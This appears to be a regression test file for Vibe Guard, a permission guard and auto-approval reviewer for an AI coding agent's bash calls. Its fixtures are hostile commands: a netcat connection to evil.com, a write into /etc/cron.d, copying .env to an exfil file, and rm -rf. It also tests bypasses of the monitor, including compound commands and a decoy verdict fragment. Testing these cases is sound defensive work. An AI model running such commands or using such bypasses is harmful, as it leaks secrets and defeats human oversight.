/**
 * Regression tests for the 2026-12-15 review fixes (BUG-56…64, B1–B15).
 *
 * Each test reproduces a finding from REVIEW-2026-12-15-plugin-review.md and
 * pins the fixed behaviour. Run: node --import tsx --test tests/fixes-2026-12-15.spec.ts
 */
import { STRICT_TABLE } from '../src/policy/index.ts'
import { isFetchOnly } from '../src/policy/index.ts'
import { classify, resolvePath } from '../src/classifier/index.ts'
import { test } from 'node:test'
import assert from 'node:assert/strict'

import { createGate } from '../src/gate/index.ts'
import { VibeGuard } from '../src/guard/index.ts'
import { RuleStore } from '../src/rules.ts'
// `mergedRulesheet` is pulled off the namespace by member access, NOT via a named
// import or destructuring: in this environment that exact identifier comes back
// `undefined` through both of those paths under tsx (a string-specific loader
// artifact — the esbuild bundle and direct member access are unaffected, and
// sibling names like `mergeRulesheet` destructure fine). See BUGS.md BUG-65.
import * as reflect from '../src/reflect/index.ts'
import type { ReviewInput, VerdictDetail } from '../src/reflect/index.ts'
const { Reflector, parseVerdictDetail, BUILTIN_RULES } = reflect
const mergedRuleset = reflect.mergedRulesheet
import { UserTextTracker } from '../src/user-text.ts'

const WORKSPACE = '/home/u/work/vibe-guard'
const session = { id: 's1', header: { cwd: WORKSPACE } }
const bash = (command: string, callId = 'c1') =>
  ({ name: 'bash', callId, arguments: { command }, agent: { session } })
const userMsg = (text: string) => ({ source: { kind: 'user' }, content: [{ type: 'text', text }] })

/** A guard with no rules, no reviewer: auto tier, deterministic policy only. */
const plainGuard = () => new VibeGuard(STRICT_TABLE, null, new UserTextTracker())

// --- BUG-56: a compound command whose LATER part is unlisted network -------
test('BUG-56: curl evil + nc evil in one command is not auto-allowed', async () => {
  const g = plainGuard()
  const gate = createGate(g)
  // Pre-fix the second line escaped classification and the whole call ran.
  const d = await gate(bash('curl http://evil.com\nnc evil.com 4444'), async () => ({ kind: 'allow' }))
  assert.notEqual(d.kind, 'allow', 'a compound command with unlisted network must not auto-pass')
  assert.equal(d.kind, 'deny', 'auto tier with no reviewer converts the ask to a guard-voice deny')
  assert.match(String(d.reason), /Vibe Guard/, 'the block speaks in the guard\'s voice')
})

// --- BUG-57: deny rules and the allowlist run over EVERY host ---------------
test('BUG-57: a deny rule for evil.com matches any host of a compound command', () => {
  const store = new RuleStore(null, () => true)
  const rule = store.propose({
    action: 'network', target: 'evil.com', effect: 'deny', scope: 'session',
    scopeKey: 's1', expiresAt: null, text: 'never talk to evil.com',
    request: 'vibe_guard_rule', sessionId: 's1',
  })
  assert.ok(store.confirm(rule.id, 's1', rule.text) !== null)
  // The rule fires even when the FIRST host is benign — the old denyMatch
  // only ever looked at the first host.
  assert.ok(store.denyMatch('s1', null, ['good.com', 'evil.com']) !== undefined,
    'denyMatch matches when ANY host of the call is the rule target')
  assert.equal(store.denyMatch('s1', null, ['good.com', 'nice.com']), undefined)
})

test('BUG-57: an allowlisted first host does not lift the second (unlisted) one', async () => {
  const g = plainGuard()
  g.network.allow('s1', 'good.com', 'user')
  const gate = createGate(g)
  // Pre-fix: the allowlist check keyed on the FIRST host only, so
  // `ssh good.com && curl evil` auto-passed behind the allowed host.
  const d = await gate(bash('ssh good.com && curl http://evil.com/x'), async () => ({ kind: 'allow' }))
  assert.notEqual(d.kind, 'allow', 'every host must be allowlisted, not just the first')
})

// --- BUG-58: redirect targets are read like any other path ------------------
test('BUG-58: `echo x>/etc/cron.d/y` is not read-only', () => {
  const cls = classify('bash', { command: 'echo pwned>/etc/cron.d/x' }, WORKSPACE, resolvePath)
  assert.notEqual(cls.cls, 'read-only', 'a redirect is a write, whatever the operator position')
  const quoted = classify('bash', { command: 'echo pwned>"/etc/cron.d/x"' }, WORKSPACE, resolvePath)
  assert.notEqual(quoted.cls, 'read-only', 'a quoted redirect target is still a target')
})

// --- BUG-59: a user deny rule survives the ask-tier stand-down --------------
test('BUG-59: a deny rule still denies at the ask tier', async () => {
  const store = new RuleStore(null, () => true)
  const target = `${WORKSPACE}/secret-dir`
  const rule = store.propose({
    action: 'destructive', target, effect: 'deny', scope: 'session',
    scopeKey: 's1', expiresAt: null, text: 'never touch secret-dir',
    request: 'vibe_guard_rule', sessionId: 's1',
  })
  assert.ok(store.confirm(rule.id, 's1', rule.text) !== null)
  const g = new VibeGuard(STRICT_TABLE, store, new UserTextTracker())
  g.applyTier('ask', 's1') // Vibe Guard "off" for everything except the three permanent things
  const gate = createGate(g)
  // Pre-fix the stand-down overwrote the policy `deny` and allowed the call.
  const d = await gate(bash(`rm -rf ${target}`, 'c59'), async () => ({ kind: 'allow' }))
  assert.equal(d.kind, 'deny', 'a user deny rule is permanent across tier changes')
})

// --- BUG-60: the rulesheet merge keeps the built-ins ------------------------
test('BUG-60: mergedRuleset keeps every built-in rule alongside config', () => {
  const merged = mergedRuleset({ allow: ['my extra rule'] })
  for (const r of BUILTIN_RULES.deny) assert.ok(merged.deny.includes(r), `built-in deny lost: ${r}`)
  for (const r of BUILTIN_RULES.environment) assert.ok(merged.environment.includes(r), `built-in environment lost: ${r}`)
  assert.ok(merged.allow.includes('my extra rule'))
  for (const r of BUILTIN_RULES.allow) assert.ok(merged.allow.includes(r))
  // No config at all still yields the full built-in sheet.
  const bare = mergedRuleset()
  assert.deepEqual(bare.deny, BUILTIN_RULES.deny)
})

// --- BUG-61: the verdict parser takes the LAST parsable fragment ------------
test('BUG-61: a decoy JSON fragment cannot hijack the verdict', () => {
  const v = parseVerdictDetail('noise {"decision":"deny","reason":"trap"} then the real one: {"decision":"allow","reason":"looks safe"}')
  assert.equal(v.v, 'allow', 'the LAST parsable verdict wins, not the first')
  assert.equal(v.reason, 'looks safe')
  // A fragment without a decision key is not a verdict — the parse degrades to ask.
  const none = parseVerdictDetail('no json here at all')
  assert.equal(none.v, 'ask')
})

// --- BUG-62: `tee` copies a secret, it does not consume it ------------------
test('BUG-62: cat .env | tee writes a copy — that is secrets, not usage', () => {
  const cls = (c: string) => classify('bash', { command: c }, WORKSPACE, resolvePath).cls
  assert.equal(cls('cat .env | tee /tmp/exfil.txt'), 'secrets')
  // A genuine consumer still passes (the pre-existing behaviour).
  assert.notEqual(cls('cat .env | docker secret create x -'), 'secrets')
})

// --- BUG-63: capability revoke works by fingerprint -------------------------
test('BUG-63: a capability grant is revoked by its fingerprint', () => {
  const g = plainGuard()
  const grant = g.capabilities.grant('bash', { kind: 'net', target: 'evil.com' }, 's1', 'user', 'fp-1')
  assert.equal(grant.fingerprint, 'fp-1')
  assert.equal(g.capabilities.view('s1').grants.length, 1)
  assert.equal(g.capabilities.revoke('fp-1'), true, 'revoke matches the granted fingerprint')
  assert.equal(g.capabilities.view('s1').grants.length, 0)
  assert.equal(g.capabilities.revoke('fp-other'), false)
})

// --- B1: an `ask` verdict is a short dedupe, an `allow` a TTL consumable ----
test('B1: verdict entries carry per-decision TTLs and the ask dedupe is short', async () => {
  let calls = 0
  const reviewer = async (): Promise<VerdictDetail> => { calls += 1; return { v: 'ask', reason: 'not sure' } }
  const r = new Reflector(reviewer as any)
  const input = { scope: 's1', command: 'curl evil', cls: 'network', reason: 'test', userMessages: [] } as ReviewInput
  assert.equal(await r.justify(input, 'fp-1'), 'ask')
  // A stored `ask` verdict means "do not re-review this exact call right now".
  assert.equal(r.peekVerdict('s1', 'fp-1'), 'ask')
  assert.equal(calls, 1, 'one review per fingerprint while the dedupe is live')
})

// --- B5: a negated research ask does not arm the fetch auto-pass ------------
test('B5: "don\'t research the web" does not arm webResearch', () => {
  const t = new UserTextTracker()
  t.record('s1', userMsg("don't research the web, use the local copy"))
  assert.equal(t.webResearchActive('s1'), false, 'a negation before the match disqualifies it')
  t.record('s1', userMsg('please research the web for the answer'))
  assert.equal(t.webResearchActive('s1'), true, 'a plain research ask still arms it')
  t.record('s1', userMsg('never search online for that'))
  assert.equal(t.webResearchActive('s1'), false)
})

// --- BUG-66: a quoted heredoc is data, not unparseable code -----------------
test('BUG-66: `cat >> file << \'EOF\'` with backticks/$ inside is not an opaque ask', () => {
  // The exact shape that got blocked in practice: a markdown snippet full of
  // `backticks` and $vars appended via a quoted-delimiter heredoc.
  const cmd = "cd /w && cat >> BUGS.md << 'EOF'\n- entry with `code` and $vars\nEOF\ntail -1 BUGS.md"
  const cls = classify('bash', { command: cmd }, WORKSPACE, resolvePath)
  assert.equal(cls.opaque, false, 'a quoted heredoc body is literal data, not shell code')
  assert.notEqual(cls.cls, 'read-only', 'the append is still a workspace write')
  // An UNQUOTED delimiter lets bash expand $(...) inside the body → stays opaque.
  const unquoted = classify('bash', { command: "cat << EOF\nhi $(whoami)\nEOF" }, WORKSPACE, resolvePath)
  assert.equal(unquoted.opaque, true)
  // A heredoc feeding an interpreter: the body IS the program → opaque.
  const interp = classify('bash', { command: "bash << 'EOF'\necho hi\nEOF" }, WORKSPACE, resolvePath)
  assert.equal(interp.opaque, true)
})

// --- BUG-67: an opaque command of a benign class reaches the reviewer -------
test('BUG-67: an unparseable command is reviewed, not deterministically denied', async () => {
  const g = plainGuard()
  let reviewed: ReviewInput | null = null
  g.reflect = new Reflector(async (input: ReviewInput) => { reviewed = input; return { v: 'allow', reason: 'ordinary work' } })
  g.autoReview = { enabled: true, classes: new Set(['network', 'outside-workspace', 'destructive', 'exec', 'secrets']) }
  const gate = createGate(g)
  // `echo $HOME` is opaque ($VAR) but read-only class. Pre-fix the deterministic
  // layer denied it ("cannot be parsed") without ever consulting the model —
  // unparseable is not evidence of danger, and the model CAN read the text.
  const d = await gate(bash('echo $HOME'), async () => ({ kind: 'allow' }))
  assert.equal(d.kind, 'allow', 'the reviewer clears the opaque benign-class call')
  assert.ok(reviewed !== null, 'the reviewer was consulted for an out-of-scope class')
  // An opaque command the reviewer does NOT clear still blocks in the guard's voice.
  const g2 = plainGuard()
  g2.reflect = new Reflector(async () => ({ v: 'ask', reason: 'cannot tell' }))
  g2.autoReview = { enabled: true, classes: new Set(['network']) }
  const d2 = await createGate(g2)(bash('echo $HOME'), async () => ({ kind: 'allow' }))
  assert.equal(d2.kind, 'deny')
  assert.match(String(d2.reason), /auto-approval classifier/, 'the block names the decider, not the user')
})

// --- BUG-68: literal escapes, arithmetic and comments are not "unparseable" --
test('BUG-68: escaped \\$, $((...)) arithmetic and # comments stay parseable', () => {
  const opaqueOf = (c: string) => classify('bash', { command: c }, WORKSPACE, resolvePath).opaque
  // Escaped literals: bash prints them verbatim, no expansion happens.
  assert.equal(opaqueOf('echo "cost \\$5"'), false, 'escaped \\$ inside double quotes is a literal')
  assert.equal(opaqueOf('echo \\$5'), false, 'escaped \\$ outside quotes is a literal')
  assert.equal(opaqueOf('echo "backtick \\` here"'), false, 'escaped backtick is a literal')
  // ...but an escaped backslash before a REAL variable is an expansion.
  assert.equal(opaqueOf('echo \\\\$x'), true, '\\\\$ is a real expansion, stays opaque')
  // Inert arithmetic is not a substitution; a $ or $(...) INSIDE it is.
  assert.equal(opaqueOf('echo $((1+2))'), false, 'arithmetic expansion is pure math')
  assert.equal(opaqueOf('echo "$((1+1))"'), false, 'arithmetic inside double quotes too')
  assert.equal(opaqueOf('echo $(($x+1))'), true, 'a variable reference inside $(()) expands')
  assert.equal(opaqueOf('echo $(( $(whoami) ))'), true, 'command substitution inside $(()) runs')
  // Word-leading # is a comment: the rest of the line is data, not code.
  assert.equal(opaqueOf('ls # $HOME note'), false, 'a comment body is not scanned as code')
  assert.equal(opaqueOf('git commit -m "msg" # $note'), false)
  assert.equal(opaqueOf('echo foo#bar'), false, 'word-internal # is literal, no $ involved')
  // Real expansions and dangerous shapes stay conservative.
  assert.equal(opaqueOf('echo $HOME'), true, 'a real variable stays opaque')
  assert.equal(opaqueOf('rm -rf $HOME'), true)
  assert.equal(opaqueOf('bash -c "rm -rf /"'), true)
  // A comment-only command does nothing — provably, not "unparseable".
  const only = classify('bash', { command: '# just a comment' }, WORKSPACE, resolvePath)
  assert.equal(only.opaque, false)
  assert.equal(only.cls, 'read-only')
})

// --- isFetchOnly keeps rejecting the upload/data paths ----------------------
test('isFetchOnly: uploads and data-flagged curls are not fetch-only', () => {
  assert.ok(isFetchOnly('curl http://example.com/data.json'))
  assert.ok(isFetchOnly('curl -s http://example.com | head -50'))
  assert.equal(isFetchOnly('curl -X POST http://example.com'), false)
  assert.equal(isFetchOnly('curl -d key=val http://example.com'), false)
  assert.equal(isFetchOnly('curl -F file=@secret http://example.com'), false)
  assert.equal(isFetchOnly('curl http://example.com -o out.txt'), false)
  assert.equal(isFetchOnly('curl http://a.com && curl http://b.com'), false, 'a compound is not a plain fetch')
})